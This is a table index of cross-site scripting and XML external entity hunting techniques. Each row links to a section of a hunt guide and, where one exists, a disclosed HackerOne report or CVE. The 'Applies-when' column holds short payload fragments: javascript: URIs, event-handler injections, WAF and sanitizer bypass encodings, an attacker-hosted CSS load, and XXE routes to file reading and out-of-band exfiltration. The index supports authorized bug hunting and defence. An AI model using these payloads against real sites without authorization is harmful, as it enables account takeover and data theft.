| Unclosed void-element with absorbed quote | when > filtered; trailing x=y absorbs | hunt-xss.md → Disclosed Report Techniques | - |
| Marketo prefix-check bypass (cross-TLD) | indexOf(event.origin)===0; register app-sj17.ma | hunt-xss.md → Disclosed Report Techniques | - |
| Shopify Embedded SDK gadget bank | remoteRedirect / Modal.initialize data.src javascript: | hunt-xss.md → Disclosed Report Techniques | - |
| reveal.js postMessage RPC → innerHTML | addKeyBinding description HTML | hunt-xss.md → Disclosed Report Techniques | - |
| html="true" framework attr (Panorama/Steam) | Label html=true; OpenExternalBrowserURL file:// RCE | hunt-xss.md → Disclosed Report Techniques | - |
| Desktop client renders server error body | Nextcloud Windows client privileged dialog | hunt-xss.md → Disclosed Report Techniques | - |
| Desktop file:// iframe arbitrary file read | Rocket.Chat Desktop admin Home Body | hunt-xss.md → Disclosed Report Techniques | - |
| Web-torrent .torrent filename XSS | localhost:<port> UI; service worker persistence | hunt-xss.md → Disclosed Report Techniques | - |
| Branch-name stored XSS in notification email | git client creates branch; MR email renders | hunt-xss.md → Disclosed Report Techniques | - |
| Cookie NAME (not value) reflection | cookie name payload; sibling-subdomain XSS sets | hunt-xss.md → Disclosed Report Techniques | - |
| Cookie-reflection + cookie-reader endpoint chain | /cookies?name=X&value=Y setter/echo; noscript-only | hunt-xss.md → Disclosed Report Techniques | - |
| Scraped-content reflection (URL-analysis tools) | SEO grader echoes attacker's img src | hunt-xss.md → Disclosed Report Techniques | - |
| Email-ingestion sink | email Subject payload → inbox viewer HTML | hunt-xss.md → Disclosed Report Techniques | - |
| Dynamic SVG template injection | svg/core/logo?color=f00"/&gt;; form-action missing | hunt-xss.md → Disclosed Report Techniques | - |
| OAuth token-harvest stored XSS chain | FB SDK; login-CSRF + logout-CSRF | hunt-xss.md → Disclosed Report Techniques | - |
| Watch-expression constant override (IDE/debugger) | get_datetime override; collaborator re-validates | hunt-xss.md → Disclosed Report Techniques | - |
| target=_blank opener abuse on stored config link | stored javascript: + opener CSRF-token theft (Grafana) | hunt-xss.md → Disclosed Report Techniques | - |
| Email List-Unsubscribe javascript: URI stored XSS | RFC 2369 webmail renders unsubscribe href | hunt-xss.md → Disclosed Report Techniques | CVE-2025-68673 |
| JS-eval sandbox escape (notevil) | Function ctor reachability; react-schema-form | hunt-xss.md → Disclosed Report Techniques | - |
| WYSIWYG code-view→normal-view re-parse (Froala) | iframe srcdoc on switch back | hunt-xss.md → Disclosed Report Techniques | CVE-2019-19935 |
| Reference-redaction double-encode flaw | data-original stores HTML-encoded; redactor decodes | hunt-xss.md → Disclosed Report Techniques | - |
| CSTI via sandboxed __proto__ URL parsing | Wistia ?__proto__.innerHTML; Swiftype deparam | hunt-xss.md → Disclosed Report Techniques | - |
| \uXXXX-escape bypass of HTML-encoding | decodes when read into JS var | hunt-xss.md → Disclosed Report Techniques | - |
| Electron RCE from XSS | RegExp.prototype.test overwrite → shell.openExternal | hunt-xss.md → Disclosed Report Techniques | - |
| Referer-gated download smuggling | .torrent with Referer else .bat → RCE | hunt-xss.md → Disclosed Report Techniques | - |
| Legacy active-content upload (Java Applet) | .class/.jar served as image/jpeg | hunt-xss.md → Disclosed Report Techniques | - |
| Rails ActiveStorage disposition=inline | ProxyController honors inline; no CSP | hunt-xss.md → Disclosed Report Techniques | - |
| WebVTT subtitle/caption file upload | Flash player renders cue text as HTML | hunt-xss.md → Disclosed Report Techniques | - |
| VAST/VMAP ad-spec metadata carrier | cta_open_url javascript:; $.get(e) no-datatype | hunt-xss.md → Disclosed Report Techniques | - |
| JWPlayer embed reconfiguration via query params | params[vars][logo][link]=data:text/html;base64 | hunt-xss.md → Disclosed Report Techniques | - |
| Stored username → Flash widget same-origin SWF | Name field loads external SWF | hunt-xss.md → Disclosed Report Techniques | - |
| Sanitizer-tooltip SVG external load | use xlink:href; foreignObject iframe srcdoc; CI MIME flip | hunt-xss.md → Disclosed Report Techniques | - |
| Google Tag Manager container ID as script sink | redditmedia.com/gtm/jail?id=GTM-<attacker> | hunt-xss.md → Disclosed Report Techniques | - |
| GitLab CI stored XSS | job/dependency NAMES in failure_message .html_safe | hunt-xss.md → Disclosed Report Techniques | - |
| Cloud-Save settings API localStorage XSS | POST /settings.js; 30-char limit bypass via URL fragment | hunt-xss.md → Disclosed Report Techniques | - |
| Package-registry HTML listing | PyPI requires_python in <a data-requires-python> | hunt-xss.md → Disclosed Report Techniques | - |
| OpenAPI JSON in repo blob viewer | SwaggerUIBundle description HTML; data-remote UJS | hunt-xss.md → Disclosed Report Techniques | - |
| postMessage → React component state | Polaris {ast:{code:...}} JSX from message | hunt-xss.md → Disclosed Report Techniques | - |
| Third-party ad lib document.write of page URL | ?term=#asdf'-alert(...) | hunt-xss.md → Disclosed Report Techniques | - |
| URL param in server-generated share-button JS | sharer.php?u=<URL> raw in onclick | hunt-xss.md → Disclosed Report Techniques | - |
| Native WebView postMessage → evaluateJavaScript UXSS | Brave iOS U2F; version param into evaluateJavaScript | hunt-xss.md → Disclosed Report Techniques | - |
| AngularJS ng-csp mode in srcdoc iframe | *.cloudflare.com script-src; ng-on-error | hunt-xss.md → Disclosed Report Techniques | - |
| Unicode-escape length-limit bypass | ñ → \u00f1; /\u00f1 parses as //u00f1 comment | hunt-xss.md → Disclosed Report Techniques | - |
| window.name carrier past length limits | stored <svg onload=eval(name)> | hunt-xss.md → Disclosed Report Techniques | - |
| Octal escapes in <style> values | url(cid://\00003c...); Stimulus data-controller CSRF | hunt-xss.md → Disclosed Report Techniques | - |
| WAF permissive with param NAMES not values | '+document.write`${...}`+' in input NAME | hunt-xss.md → Disclosed Report Techniques | - |
| Outbound marketing email greets by name | username payload in Hi &lt;name&gt; email body | hunt-xss.md → Disclosed Report Techniques | - |
| Lead-form → email-notification HTML injection | xsrf-token leak from email source | hunt-xss.md → Disclosed Report Techniques | - |
| Email-template merge-field insert | campaign email renders stored value raw | hunt-xss.md → Disclosed Report Techniques | - |
| Multipart field NAME as sink | name="properties[Artwork file<onmouseover>]" | hunt-xss.md → Disclosed Report Techniques | CVE-2017-18024 |
| WYSIWYG source button stores raw | rich-text Source button bypasses sanitizer | hunt-xss.md → Disclosed Report Techniques | - |
| Upload rejection error reflects filename | You are not allowed to upload 'payload' | hunt-xss.md → Disclosed Report Techniques | - |
| base href in chat message → notification email | rewrites all links in email | hunt-xss.md → Disclosed Report Techniques | - |
| Header-reflection: Host and custom headers | Who-Platform / X-Forwarded-Host in 400 title | hunt-xss.md → Disclosed Report Techniques | - |
| Referer-derived script load | document.write builds path from document.referrer | hunt-xss.md → Disclosed Report Techniques | - |
| PDF.js viewer XSS | crafted PDF body in in-app viewer; Safari/Firefox | hunt-xss.md → Disclosed Report Techniques | CVE-2018-5158 |
| Outdated packaged-component sinks | PDF.js, CKEditor, bootbox, Reveal.js, Swiper, marker.js | hunt-xss.md → Disclosed Report Techniques | - |
| AEM Cloud /.rum Fastly edge-worker package-CDN stored XSS | delimiter-less prefix allowlist; edge proxies NPM CDNs | hunt-xss.md → Disclosed Report Techniques | CVE-2025-47114 CVE-2025-47115 |
| Tab/newline URL-normalization differential | WHATWG strips %09; decodeURI misses .. | hunt-xss.md → Disclosed Report Techniques | CVE-2025-47114 |
| Encoding-allowlist %5e smuggle | segment with %5e carries extra %09/%2f/%3f | hunt-xss.md → Disclosed Report Techniques | CVE-2025-47115 |
| Cache-capitalize path to pin Unpkg XSS | case-insensitive Unpkg; long-expiry CDN | hunt-xss.md → Disclosed Report Techniques | - |
| Dual-context probe (script + Angular) | one payload covers both contexts | hunt-xss.md → Disclosed Report Techniques | - |
| DOM XSS via document.location.replace(location.search) | whole query becomes destination URL | hunt-xss.md → Disclosed Report Techniques | - |
| document.write iframe-src concatenation | param split on ? into iframe src; &#'onload= | hunt-xss.md → Disclosed Report Techniques | - |
| jQuery $( ) wrapping attacker-controlled source | $(n.getMainTweet().source).attr("href") | hunt-xss.md → Disclosed Report Techniques | - |
| Stored XSS in profile/metadata fields | username, bio, tags, labels, org names | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Hidden parameter discovery in source | var=, ="", Arjun; append ?hiddenvar= | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Google Dork for XSS candidates | site:target inurl:".php?" reflection | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Identify WAF before testing | WhatWaf; fingerprint from headers | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Examine error pages (404/403/500) | .htaccess 403; error reflects input | hunt-xss.md → Step-by-Step Hunting Methodology | - |
| Self-XSS → ATO via login CSRF | self-XSS only reproduces on attacker account | hunt-xss.md → Related Skills & Chains | - |
| CSP-blocked XSS downgraded to meta refresh | connect-src localhost leaks; open redirect | hunt-xss.md → Disclosed Report Citations | H1 #1880896 |
| Flash video-js readyFunction CSP object-src gap | IE11 not blocked by CSP | hunt-xss.md → Disclosed Report Citations | H1 #182160 |
| Rendertron SSRF-render sets base href | /render/&lt;url&gt; wraps HTML + base | hunt-xss.md → Disclosed Report Citations | H1 #1853061 |
| Attribute-only injection past "<." tag-block | no &lt; needed; full-viewport onmouseover | hunt-xss.md → Disclosed Report Citations | H1 #186554 |
| jQuery hash DOM XSS attribute-selector injection | #a.remote[href$=&lt;img onerror | hunt-xss.md → Disclosed Report Citations | H1 #188185 |
| logout ?home=javascript: return-to-app link | javascript:(alert)() on return link | hunt-xss.md → Disclosed Report Citations | H1 #1882592 |
| CRLF-inside-attribute WAF bypass | &lt;HTMl%0Aonmouseover%0A= | hunt-xss.md → Disclosed Report Citations | H1 #1882751 |
| Dead Elastic Beanstalk subdomain script-load | EB subdomain claim → XSS | hunt-xss.md → Disclosed Report Citations | H1 #188972 |
| localStorage.setItem sink (Informatica) | POST-only; GET 302-strips | hunt-xss.md → Disclosed Report Citations | H1 #200034 |
| RDoc case-mixed scheme bypass | XSS[JaVaScriPt:alert(1)] | hunt-xss.md → Disclosed Report Citations | H1 #200693 |
| Poll-answer full-viewport overlay | style position:fixed border:999em | hunt-xss.md → Disclosed Report Citations | H1 #2012636 |
| rename to .html + EXIF → nodeBB HTML serve | wrong auto-mime on upload | hunt-xss.md → Disclosed Report Citations | H1 #202354 |
| reStructuredText anonymous hyperlink | `text`__. __ javascript:alert(1) | hunt-xss.md → Disclosed Report Citations | H1 #205497 |
| Textile markup javascript: link | "Security test link":javascript: | hunt-xss.md → Disclosed Report Citations | H1 #205498 |
| style-attr expression() breakout | p=airFiber);xss:expression(alert(1)); | hunt-xss.md → Disclosed Report Citations | H1 #208622 |
| javascript:// fake-authority scheme (Jira preview) | javascript://alert();%2f%2f@ | hunt-xss.md → Disclosed Report Citations | H1 #212721 |
| URL-prefix-validated param breakout | siteBaseUrl=http://googl.com/%0a&lt;body onload | hunt-xss.md → Disclosed Report Citations | H1 #213190 |
| cookie→admin-stored XSS (_landing_page) | javascript: in landing page before checkout | hunt-xss.md → Disclosed Report Citations | H1 #214044 |
| Shopify Embedded App SDK twine Modal.input | data-define → new Function with($context) | hunt-xss.md → Disclosed Report Citations | H1 #217790 |
| WAF on*/script blacklist bypass (Firefox) | onbeforescriptexecute + 11 missed events | hunt-xss.md → Disclosed Report Citations | H1 #218226 |
| Git submodule url javascript: | .gitmodules url = javascript:alert | hunt-xss.md → Disclosed Report Citations | H1 #218872 |
| video source onerror javascript: in path segment | ; path segment reflection | hunt-xss.md → Disclosed Report Citations | H1 #219170 |
| chat.postMessage attachments image_url gate | fields value renders only when image_url set | hunt-xss.md → Disclosed Report Citations | H1 #219957 |
| Algolia browser-extension innerHTML | search terms/repo names | hunt-xss.md → Disclosed Report Citations | H1 #220494 |
| WP theme-editor Template Name comment | file-header comment → admin editor list | hunt-xss.md → Disclosed Report Citations | H1 #220903 |
| Nextcloud Text ctrl-shift-v plaintext paste | innerHTML before schema filter | hunt-xss.md → Disclosed Report Citations | H1 #2211561 |
| Angular 1 $evalAsync astNode override | ng-bindable attr | hunt-xss.md → Disclosed Report Citations | H1 #221893 |
| multi-context closer polyglot (srcset) | */ close + Onerror=confirm | hunt-xss.md → Disclosed Report Citations | H1 #222040 |
| Keycloak POST JSON object KEY echo | {"&lt;img onerror...&gt;/":1} | hunt-xss.md → Disclosed Report Citations | CVE-2021-20323 H1 #2221104 |
| stored Angular CSTI in name edit | symbols restricted at register not edit | hunt-xss.md → Disclosed Report Citations | H1 #222224 |
| Weblate stored Editor Link javascript: | fires on Source-String click | hunt-xss.md → Disclosed Report Citations | H1 #223331 |
| Weblate case-mixed scheme self-XSS | javaScript:alert | hunt-xss.md → Disclosed Report Citations | H1 #223692 |
| GitLab Banzai mXSS HTML4 vs HTML5 | svg style img/src onerror | hunt-xss.md → Disclosed Report Citations | H1 #2257080 |
| stored XSS fires only in IE11 (no CSP support) | browser-CSP nuance | hunt-xss.md → Disclosed Report Citations | H1 #226203 |
| Shopify theme_handle single-quote breakout | ?theme_handle=xx'-alert(...)-' | hunt-xss.md → Disclosed Report Citations | H1 #226428 |
| canonical link attr + WAF stack | %u0022 blocks %22; == prefix; confirm(/-/g | hunt-xss.md → Disclosed Report Citations | H1 #227486 |
| image_url=data:text/html;base64 | open-image-in-new-window click | hunt-xss.md → Disclosed Report Citations | H1 #227809 |
| Weblate format-string scheme injection | %(branch)s:alert(1) | hunt-xss.md → Disclosed Report Citations | H1 #229735 |
| PHP strip_tags keeps attributes | " onfocus="alert(1)" autofocus | hunt-xss.md → Disclosed Report Citations | H1 #230029 |
| Zomato mobile script-context breakout | --&gt;&lt;/script&gt;&lt;svg/onload | hunt-xss.md → Disclosed Report Citations | H1 #230119 |
| CSTI detect in checkout billing fields | {{1+1}}→2 Angular not Jinja | hunt-xss.md → Disclosed Report Citations | H1 #230232 |
| Rails t() _html suffix html_safe | unescaped :default; Action View only | hunt-xss.md → Disclosed Report Citations | CVE-2020-15169 H1 #2303609 |
| postMessage + hasOwnProperty File name bypass | read-only .name not own property | hunt-xss.md → Disclosed Report Citations | H1 #231053 |
| ASP.NET ResolveUrl ~/ path reflection | onload=print`` backtick dodge | hunt-xss.md → Disclosed Report Citations | H1 #3166579 |
| server-side bracket-template \x3c hex | [[ const n='${name}' ]] | hunt-xss.md → Disclosed Report Citations | H1 #317125 |
| OnFocus XOR backtick call-expression | ;1^(print)``^1 | hunt-xss.md → Disclosed Report Citations | H1 #3269780 |
| path-concat open redirect javascript: | sign-inhttps://host/javascript:alert(1)/ | hunt-xss.md → Disclosed Report Citations | H1 #330008 |
| npm static dir-list filename XSS | "><iframe src="malware_frame.html"> | hunt-xss.md → Disclosed Report Citations | H1 #331110 |
| DM-compose text param HTML injection | CSP-blocked polyglot | hunt-xss.md → Disclosed Report Citations | H1 #341908 |
| CSS-escape string-token breakout Roundcube | content:"\0026quot;; background:url | hunt-xss.md → Disclosed Report Citations | H1 #3443563 |
| $.getScript(urlParams.indicatorsFile) | hash-param remote script | hunt-xss.md → Disclosed Report Citations | H1 #351275 |
| XLSX cell script → HTML td | exceljs parse preview | hunt-xss.md → Disclosed Report Citations | H1 #356809 |
| unquoted url() paren-breakout | data:image/png,x);background:url | hunt-xss.md → Disclosed Report Citations | H1 #3590583 |
| position: fixed !important CSS sanitizer bypass | strcasecmp exact match defeat | hunt-xss.md → Disclosed Report Citations | H1 #3590586 |
| cookie tossing + attachment HTML Roundcube ATO | Domain=.target.local Path=/index.php/xss | hunt-xss.md → Disclosed Report Citations | H1 #3594137 |
| filename button formaction email ATO | Take over.zip → email_addresses POST | hunt-xss.md → Disclosed Report Citations | H1 #3608199 |
| postMessage validates e.source not origin | attacker popup becomes opener | hunt-xss.md → Disclosed Report Citations | H1 #374919 |
| GDPR HTML export raw msg+username | file:// context | hunt-xss.md → Disclosed Report Citations | H1 #3779690 |
| webtorrent hash file:// download | a[download] href=location.hash.slice(1) | hunt-xss.md → Disclosed Report Citations | H1 #378864 |
| MITM body-field relocation integrity bypass | content-hash identical byte-length | hunt-xss.md → Disclosed Report Citations | H1 #380045 |
| WP contributor post_meta → shortcode stored XSS | register_post_type contributor-gap | hunt-xss.md → Disclosed Report Citations | H1 #402753 |
| broken-theme folder-name reflection | theme FOLDER name unescaped | hunt-xss.md → Disclosed Report Citations | H1 #406289 |
| Apache chunked+CL 400 page raw body XSS | sapi_apache2.c | hunt-xss.md → Disclosed Report Citations | H1 #409986 |
| whitespace-inside-scheme javascript\\n: | contiguous scheme check miss | hunt-xss.md → Disclosed Report Citations | H1 #4114 |
| Shopify.API.setWindowLocation cookie stuffing | RFC-6265 longer-path cookie priority | hunt-xss.md → Disclosed Report Citations | H1 #422043 |
| trust-any-tenant postMessage createMapAndMarkers | shared checkout origin | hunt-xss.md → Disclosed Report Citations | H1 #423218 |
| javascripT:paypal.com allowlist + UPPERCASE global | \x28 hex dodge | hunt-xss.md → Disclosed Report Citations | H1 #425200 |
| htthttpps substring-removal reassembly | emoticon parsing; $.ajax auto-eval | hunt-xss.md → Disclosed Report Citations | H1 #429298 |
| Rails Active Storage .mml MathML | math href javascript: Firefox | hunt-xss.md → Disclosed Report Citations | H1 #429873 |
| chained ?q= → innerHTML=location.hash | payload in fragment | hunt-xss.md → Disclosed Report Citations | H1 #435144 |
| moogaloop.swf cdn_url SharedObject | persistent attacker SWF | hunt-xss.md → Disclosed Report Citations | H1 #44512 |
| reflected error-dialog actually STORED | unsanitized ID persists | hunt-xss.md → Disclosed Report Citations | H1 #450315 |
| AV URL-Advisor universal XSS | first-party balloon + postMessage + clickjacking | hunt-xss.md → Disclosed Report Citations | H1 #463915 |
| IE&lt;10 MIME-sniffs text/plain as HTML | cure53 | hunt-xss.md → Disclosed Report Citations | H1 #472543 |
| branch-name stored XSS via git client | UI blocks, git doesn't → MR email | hunt-xss.md → Disclosed Report Citations | H1 #496973 |
| esc_url() bypass javascript%u003A | %u encoding after sanitize | hunt-xss.md → Disclosed Report Citations | H1 #497724 |
| Marketo indexOf origin prefix bypass | app-sj17.ma different TLD | hunt-xss.md → Disclosed Report Citations | H1 #499030 |
| ?extcss=//attacker remote CSS link | createElement link href=param | hunt-xss.md → Disclosed Report Citations | H1 #500436 |
| GitLab project-import cached_markdown_version void | note_html + CACHE_COMMONMARK_VERSION | hunt-xss.md → Disclosed Report Citations | H1 #508184 |
| wp_targeted_link_rel attribute-position regex | BuddyPress title quote inject | hunt-xss.md → Disclosed Report Citations | H1 #509930 |
| GitLab Wiki hierarchical-link scheme injection | slug=javascript + [XSS](.alert(1);) | hunt-xss.md → Disclosed Report Citations | H1 #526325 |
| complementary-param gating (xtl_*) | payload only fires with sibling params | hunt-xss.md → Disclosed Report Citations | H1 #531042 |
| gnar /cookies?name=X&value=Y noscript-only | HttpOnly cookie read | hunt-xss.md → Disclosed Report Citations | H1 #534450 |
| SEO store-grader scraped img src | attacker page planted src | hunt-xss.md → Disclosed Report Citations | H1 #56779 |
| dynamic SVG template color breakout | form-action missing phishing form | hunt-xss.md → Disclosed Report Citations | H1 #605915 |
| Steam Panorama html=true Label → RCE | OpenExternalBrowserURL file:// calc.exe | hunt-xss.md → Disclosed Report Citations | H1 #631956 |
| stored-XSS OAuth harvest FB SDK | login-CSRF + logout-CSRF chain | hunt-xss.md → Disclosed Report Citations | H1 #632017 |
| WP stripcslashes shortcode_parse_atts | \x3a→: after esc_url; admin re-save | hunt-xss.md → Disclosed Report Citations | H1 #633231 |
| RDoc image-link syntax skips sanitize | reverse tabnabbing overlay | hunt-xss.md → Disclosed Report Citations | H1 #662287 |
| IDE watch-expression constant override | get_datetime returns payload | hunt-xss.md → Disclosed Report Citations | H1 #684544 |
| Nextcloud desktop client server error body | &lt;A HREF="file:///.../calc.exe"&gt; RCE | hunt-xss.md → Disclosed Report Citations | H1 #685552 |
| SyntaxHighlighter autolinker no protocol allowlist | [code]javascript://%0dalert | hunt-xss.md → Disclosed Report Citations | H1 #707720 |
| IRCCloud pastebin leading \\r\\n sanitizer bypass | sanitizer anchored first line | hunt-xss.md → Disclosed Report Citations | H1 #7121 |
| high-hex %80–%FF WAF bypass | between %2522 and %2520 | hunt-xss.md → Disclosed Report Citations | H1 #716761 |
| Rocket.Chat Desktop file:// iframe hosts read | arbitrary file read | hunt-xss.md → Disclosed Report Citations | H1 #724153 |
| cookie NAME reflection Registration.aspx | zzz&lt;script&gt;=zzz;path=/;domain=.mil | hunt-xss.md → Disclosed Report Citations | H1 #728001 |
| Rocket.Chat AutoLinker Symbol.hasInstance eval | Array.prototype[Symbol.hasInstance]=eval | hunt-xss.md → Disclosed Report Citations | H1 #735638 |
| Camo image proxy CSS-escape URL filter | u\72l(http://foo.com) | hunt-xss.md → Disclosed Report Citations | H1 #745953 |
| htmr React entity decode via real-DOM | #&lt;img/src/onerror=...&gt; | hunt-xss.md → Disclosed Report Citations | H1 #753971 |
| Rails link_to params[:back] javascript: | ?back=javascript%3Aalert | hunt-xss.md → Disclosed Report Citations | H1 #755354 |
| email-ingestion Subject stored XSS | inbox email viewer renders subject | hunt-xss.md → Disclosed Report Citations | H1 #7919 |
| notevil sandbox escape react-schema-form | Function ctor; condition field | hunt-xss.md → Disclosed Report Citations | H1 #809012 |
| WP post-editor mXSS audio audio src | HTML-tab→Visual-tab switch | hunt-xss.md → Disclosed Report Citations | H1 #81736 |
| sanitizer-tooltip SVG external load (GitLab) | use xlink:href foreignObject srcdoc | hunt-xss.md → Disclosed Report Citations | H1 #831962 |
| reference-redaction double-encode data-original | redactor decodes on re-render | hunt-xss.md → Disclosed Report Citations | H1 #836649 |
| upload.twitter.com .test extension MIME sniff | AppCache manifest | hunt-xss.md → Disclosed Report Citations | H1 #84601 |
| unicode-escape length-limit ñ → \\u00f1 | /\u00f1 parses as //u00f1 comment | hunt-xss.md → Disclosed Report Citations | H1 #85488 |
| redditmedia GTM container ID script sink | ?id=GTM-&lt;attacker&gt;; cookie bomb DoS | hunt-xss.md → Disclosed Report Citations | H1 #862882 |
| share-button onclick window.open param | ?x=');alert(1)// | hunt-xss.md → Disclosed Report Citations | H1 #87168 |
| stored username Flash widget SWF | Name field external SWF same-origin | hunt-xss.md → Disclosed Report Citations | H1 #87577 |
| WebVTT subtitle Flash player cue text | caption activation | hunt-xss.md → Disclosed Report Citations | H1 #88508 |
| VAST cta_open_url javascript: | $.attr href; $.get(e) remote JS | hunt-xss.md → Disclosed Report Citations | H1 #88719 |
| third-party ad document.write page URL | ?term=#asdf'-alert | hunt-xss.md → Disclosed Report Citations | H1 #889041 |
| postMessage → React state Polaris | {ast:{code:...}} | hunt-xss.md → Disclosed Report Citations | H1 #894518 |
| Electron RegExp.prototype.test + openExternal | shell.openExternal file:// RCE | hunt-xss.md → Disclosed Report Citations | H1 #899964 |
| swfupload.swf buttonText + reload race | buttonAction=-120 past MouseClick | hunt-xss.md → Disclosed Report Citations | H1 #91421 |
| outbound email greets by name | Hi &lt;name&gt; unescaped | hunt-xss.md → Disclosed Report Citations | H1 #92111 |
| Cloud-Save settings localStorage XSS | 30-char limit; fragment read | hunt-xss.md → Disclosed Report Citations | H1 #921635 |
| Froala code-view iframe srcdoc | CVE-2019-19935; rich-view switch | hunt-xss.md → Disclosed Report Citations | CVE-2019-19935 H1 #938683 |
| Rails ActiveStorage ProxyController disposition=inline | no CSP on blob/SVG | hunt-xss.md → Disclosed Report Citations | H1 #949513 |
| GitLab CI failure_message .html_safe | job/dependency NAMES iframe srcdoc | hunt-xss.md → Disclosed Report Citations | H1 #950190 |
| JWPlayer params[vars] logo link data: | setup() var injection | hunt-xss.md → Disclosed Report Citations | H1 #95640 |
| window.name carrier past length limit | &lt;svg onload=eval(name)&gt; + attacker iframe | hunt-xss.md → Disclosed Report Citations | H1 #96229 |
| Referer-gated .torrent vs .bat | Brave validation bypass; RCE/XSS | hunt-xss.md → Disclosed Report Citations | H1 #963155 |
| dailymotion shortcode param stored XSS | [dailymotion id=x8oma9"&gt;...] | hunt-xss.md → Disclosed Report Citations | H1 #974271 |
| Slack Java Applet .class as image/jpeg | active content trusted origin | hunt-xss.md → Disclosed Report Citations | H1 #97657 |
| \\uXXXX-escape HTML-encode DOM flow | acronis partners | hunt-xss.md → Disclosed Report Citations | H1 #979204 |
| param NAME into generated-demo JS string | Cloudflare bypass; document.write template | hunt-xss.md → Disclosed Report Citations | H1 #98012 |
| HEY email CSS octal-escape cid: | url(cid://\00003c); Stimulus CSRF | hunt-xss.md → Disclosed Report Citations | H1 #982291 |
| Wistia __proto__.innerHTML pollution | elem.fromObject gadget; angular.js srcdoc ng-csp | hunt-xss.md → Disclosed Report Citations | H1 #986386 |
| Brave iOS U2F postMessage evaluateJavaScript | version param UXSS top frame | hunt-xss.md → Disclosed Report Citations | H1 #993670 |
| Swiftype deparam-in-hash __proto__ | $.each(config.install.hooks, eval) | hunt-xss.md → Disclosed Report Citations | H1 #998398 |
| PDF.js viewer CVE-2018-5158 | Safari/Firefox not Chrome | hunt-xss.md → Disclosed Report Citations | CVE-2018-5158 H1 #819863 |
| HEY.com CDATA opening-construct mXSS | &lt;svg&gt;&lt;![CDATA[&gt; breakout | hunt-xss.md → Disclosed Report Citations | H1 #988272 |
| AEM Cloud /.rum edge-worker persistent XSS | startsWith delimiter-less; npm package name extends prefix | hunt-xss.md → Disclosed Report Techniques | CVE-2025-47114 CVE-2025-47115 |
| credentialless-iframe self-XSS elevation | Stored Self-XSS + credentialless frames same-origin | hunt-xss.md → Disclosed Report Techniques | - |
| List-Unsubscribe SSRF/XSS gadget | RFC 2369 webmail javascript: URI | hunt-xss.md → Disclosed Report Techniques | CVE-2025-68673 |

## XXE

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Inline-entity probe before SYSTEM escalate | any XML endpoint; confirm parser expands entities | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| Java SAX/DOM/JAXB default expand SYSTEM | Tomcat/Servlet; XMLInputFactory/SAXParser | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| PHP DOMDocument/simplexml with LIBXML_NOENT | PHP X-Powered-By + XML ingest | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| .NET XmlDocument/XmlReader without DtdProcessing=Prohibit | IIS + aspx/SOAP legacy | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| Python lxml ≥5 / etree ≥3.7.1 hardened | Python stack — SYSTEM dropped | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| Ruby Nokogiri DTDLOAD opt-in | only when ParseOptions::DTDLOAD set | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| Older Struts / IoT / OOXML re-parse vulnerable | legacy Java, firmware, Office re-parse | hunt-xxe.md → Parser-ecosystem vulnerability matrix | - |
| SOAP/SXMP servlet XXE error-based file read | numeric field type-conversion error | hunt-xxe.md → Disclosed Report Citations | H1 #248668 |
| Blind OOB ping-only XXE (no exfil) | sandboxed parser; prove parser only | hunt-xxe.md → Disclosed Report Citations | H1 #154096 |
| Login POST blind XXE via external DTD | Content-Type application/xml on /login | hunt-xxe.md → Disclosed Report Citations | H1 #105980 |
| Content-Type swap JSON→XML JAXB XXE | JSON accepted but JAXB re-parses as XML | hunt-xxe.md → Disclosed Report Citations | H1 #106797 |
| Login API XXE with FTP OOB exfil | egress FTP open; file in FTP username | hunt-xxe.md → Disclosed Report Citations | H1 #105753 |
| XLSX workbook import XXE (sheet1.xml) | Office import; xl/worksheets/sheet1.xml | hunt-xxe.md → Disclosed Report Citations | H1 #105434 |
| SAML SSO base64 SAMLResponse XXE | /sso form param base64 XML | hunt-xxe.md → Disclosed Report Citations | H1 #106865 |
| JPEG XMP-metadata avatar upload XXE | edit-profile-avatar; XMP packet DOCTYPE | hunt-xxe.md → Disclosed Report Citations | H1 #836877 |
| SVG renamed .jpg extension-masking XXE | content-sniffed upload; extension cosmetic | hunt-xxe.md → Disclosed Report Citations | H1 #104620 |
| WordPress Media Library .wav RIFF XXE PHP 8 | simplexml_load_string LIBXML_NOENT | hunt-xxe.md → Disclosed Report Citations | H1 #1095645 |
| Server-side crawler sitemap XXE | Elastic/Semrush crawl/fetch URL feature | hunt-xxe.md → Disclosed Report Citations | H1 #1156748 H1 #312543 |
| combine.dtd param→general-entity URL-path exfil | crawler sitemap; full file/dir in request path | hunt-xxe.md → Disclosed Report Citations | H1 #312543 |
| URL-fetch / image-proxy XXE | /x.js?u= or similar fetch-URL endpoint | hunt-xxe.md → Disclosed Report Citations | H1 #486732 |
| PeopleSoft PUBLIC-doctype XXE | /PSIGW PeopleSoftServiceListeningConnector | hunt-xxe.md → Disclosed Report Citations | H1 #227880 |
| PeopleSoft XXE→Axis WSDD deploy→RCE | localhost AdminService SSRF; WSDD deployment | hunt-xxe.md → Disclosed Report Citations | CVE-2017-3548 H1 #710654 |
| PKI cert-enrollment REST XXE | /ca/rest/certrequests; comment-encased XML decl WAF | hunt-xxe.md → Disclosed Report Citations | H1 #2573567 |
| Tamperable upload allowlist → ASPX XXE | allow_file_type_list request param; .xml upload | hunt-xxe.md → Disclosed Report Citations | H1 #500515 |
| RapidSpellHelpFile.aspx in-band Windows file read | spell-check help endpoint | hunt-xxe.md → Disclosed Report Citations | H1 #715949 |
| Hive xpath_string() SQL-function XXE | open Hive JDBC; GCP metadata via SQL | hunt-xxe.md → Disclosed Report Citations | H1 #742808 |
| C-CDA (HL7) patient-record import XXE | healthcare XML import | hunt-xxe.md → Disclosed Report Citations | H1 #55431 |
| JAXB billion-laughs recursive entity DoS | Pippo JaxbEngine; SUPPORT_DTD true | hunt-xxe.md → Disclosed Report Citations | H1 #506791 |
| PHP unserialize→__toString→XXE→SSRF→pickle RCE | object injection feeds loadXML LIBXML_NOENT | hunt-xxe.md → Disclosed Report Citations | H1 #415501 |
